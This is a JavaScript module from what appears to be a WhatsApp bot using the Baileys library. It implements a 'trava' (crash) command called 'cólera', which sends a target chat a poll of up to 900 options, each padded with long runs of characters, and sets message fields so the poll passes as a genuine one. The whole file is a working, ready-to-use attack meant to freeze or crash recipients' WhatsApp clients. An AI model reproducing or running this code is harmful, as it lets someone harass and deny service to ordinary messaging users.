import { randomBytes } from "node:crypto";
import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, numero } from "../../../utils/travaLib.js";

const mod = {
  slug: "colera",
  nome: "cólera",
  async run(sock, jid, opts = {}) {
    const { proto } = await import("baileys");
    const n = Math.min(numero(opts, "n", 900), 900);
    const chars = Math.min(numero(opts, "chars", 120), 300);
    const campo = proto?.Message?.PollCreationMessageV3
      ? "pollCreationMessageV3"
      : "pollCreationMessage";

    await sock.relayMessage(
      jid,
      {
        messageContextInfo: { messageSecret: randomBytes(32) },
        [campo]: {
          name: "🦠 cólera",
          options: Array.from({ length: n }, (_, i) => ({
            optionName: `🦠 op${i} ${"x".repeat(chars)}`,
          })),
          selectableOptionsCount: 1,
        },
      },
      {
        messageId: novoId(),
        additionalNodes: [{ tag: "meta", attrs: { polltype: "creation" }, content: undefined }],
      }
    );
  },
};

export default {
  name: "colera",
  description: "Enquete com 900 opções longas.",
  commands: ["colera", "trava-colera"],
  usage: `${PREFIX}trava colera --n 900`,
  handle: (ctx) => executarTrava(ctx, mod),
};